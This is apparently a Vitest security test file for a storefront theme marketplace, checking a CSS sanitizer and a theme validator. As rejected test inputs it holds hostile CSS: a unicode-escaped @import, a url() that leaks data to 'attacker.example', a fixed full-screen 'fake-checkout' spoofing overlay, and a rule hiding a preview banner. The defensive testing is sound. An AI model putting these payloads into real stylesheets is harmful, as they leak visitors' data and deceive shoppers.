import { createRequire } from 'node:module';
import { describe, expect, it } from 'vitest';
import { STOREFRONT_SECTION_MANIFEST } from '../../sections/manifest';

const require = createRequire(import.meta.url);
const { sanitizeAndScopeCss } = require('../../../../../backend/services/themeMarketplace/cssSanitizer.js');
const { validateThemePayload, SECTION_TYPES } = require('../../../../../backend/services/themeMarketplace/themeValidator.js');

const buildValidTheme = (overrides: Record<string, unknown> = {}) => ({
  id: 'qa-security-theme',
  name: 'QA Security Theme',
  direction: 'rtl',
  tokens: {
    colors: {
      primary: '#111111',
      primaryForeground: '#ffffff',
      secondary: '#f5f5f5',
      secondaryForeground: '#111111',
      accent: '#2563eb',
      accentForeground: '#ffffff',
      background: '#ffffff',
      foreground: '#111111',
      muted: '#f3f4f6',
      mutedForeground: '#6b7280',
      border: '#e5e7eb',
      card: '#ffffff',
      cardForeground: '#111111',
      ring: '#111111',
    },
    typography: {
      headingFont: 'Cairo',
      bodyFont: 'Cairo',
      baseSize: '16px',
    },
    shape: {
      borderRadius: '8px',
      buttonRadius: '8px',
    },
  },
  pages: {
    home: { sections: ['hero-banner'] },
    shop: { sections: ['product-grid'] },
    pdp: { sections: ['product-info'] },
    cart: { sections: ['cart-items'] },
  },
  ...overrides,
});

describe('Backend Security Gate & Single-Source-of-Truth Registry', () => {
  it('keeps backend SECTION_TYPES synced with frontend STOREFRONT_SECTION_MANIFEST', () => {
    for (const key of Object.keys(STOREFRONT_SECTION_MANIFEST)) {
      expect(SECTION_TYPES.has(key)).toBe(true);
    }
    expect(SECTION_TYPES.has('declarative-block')).toBe(true);
    expect(SECTION_TYPES.has('container')).toBe(true);
    expect(SECTION_TYPES.has('loop')).toBe(true);
  });

  it('scopes valid customCss and blocks CSS escapes, external url(), and fixed spoofing overlays', () => {
    const clean = sanitizeAndScopeCss(
      '.hero { color: #111; background-image: url("/uploads/bg.webp"); } @media (max-width: 768px) { .hero { padding: 12px; } }',
      { themeId: 'qa-security-theme' },
    );
    expect(clean.valid).toBe(true);
    expect(clean.css).toContain('.storefront-shell[data-storefront-theme="qa-security-theme"] .hero');

    const unicodeImport = sanitizeAndScopeCss('@\\69 mport url("/uploads/a.css");', {
      themeId: 'qa-security-theme',
    });
    expect(unicodeImport.valid).toBe(false);

    const externalUrl = sanitizeAndScopeCss(
      '.track { background: url("https://attacker.example/leak?x=1"); }',
      { themeId: 'qa-security-theme' },
    );
    expect(externalUrl.valid).toBe(false);

    const spoofingOverlay = sanitizeAndScopeCss(
      '.fake-checkout { position: fixed; inset: 0; z-index: 9999; }',
      { themeId: 'qa-security-theme' },
    );
    expect(spoofingOverlay.valid).toBe(false);

    const bannerTarget = sanitizeAndScopeCss(
      '.storefront-preview-banner { display: none; }',
      { themeId: 'qa-security-theme' },
    );
    expect(bannerTarget.valid).toBe(false);
  });

  it('validates customBlocks, allowedPages, and blocks declarative-block on checkout', () => {
    const validReport = validateThemePayload(
      buildValidTheme({
        customBlocks: [
          {
            id: 'promo-card',
            label: 'بطاقة عرض',
            allowedPages: ['home'],
            fields: [{ key: 'title', label: 'العنوان', type: 'text' }],
            template: '<div class="card"><h3>{{settings.title}}</h3></div>',
            css: '.card { padding: 16px; }',
          },
        ],
        pages: {
          home: {
            sections: [
              'hero-banner',
              { type: 'declarative-block', variant: 'promo-card', settings: { title: 'عرض' } },
            ],
          },
          shop: { sections: ['product-grid'] },
          pdp: { sections: ['product-info'] },
          cart: { sections: ['cart-items'] },
        },
      }),
    );
    expect(validReport.valid).toBe(true);

    const checkoutBlocked = validateThemePayload(
      buildValidTheme({
        customBlocks: [
          {
            id: 'promo-card',
            label: 'بطاقة عرض',
            template: '<div>Hi</div>',
          },
        ],
        pages: {
          home: { sections: ['hero-banner'] },
          shop: { sections: ['product-grid'] },
          pdp: { sections: ['product-info'] },
          cart: { sections: ['cart-items'] },
          checkout: {
            sections: [{ type: 'declarative-block', variant: 'promo-card' }],
          },
        },
      }),
    );
    expect(checkoutBlocked.valid).toBe(false);
    expect(checkoutBlocked.errors.some((e: string) => e.includes('checkout'))).toBe(true);
  });
});
